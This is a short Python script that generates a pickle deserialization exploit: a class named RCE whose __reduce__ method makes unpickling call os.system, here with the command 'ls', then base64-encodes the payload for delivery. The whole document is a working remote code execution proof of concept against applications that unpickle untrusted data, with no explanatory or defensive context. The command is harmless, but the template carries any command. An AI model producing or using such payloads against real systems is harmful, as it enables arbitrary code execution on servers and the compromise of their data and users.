import pickle
import base64
import os

class RCE:
    def __reduce__(self):
        return (os.system, ('ls',)) # Command to execute

payload = base64.b64encode(pickle.dumps(RCE())).decode()
print(payload)
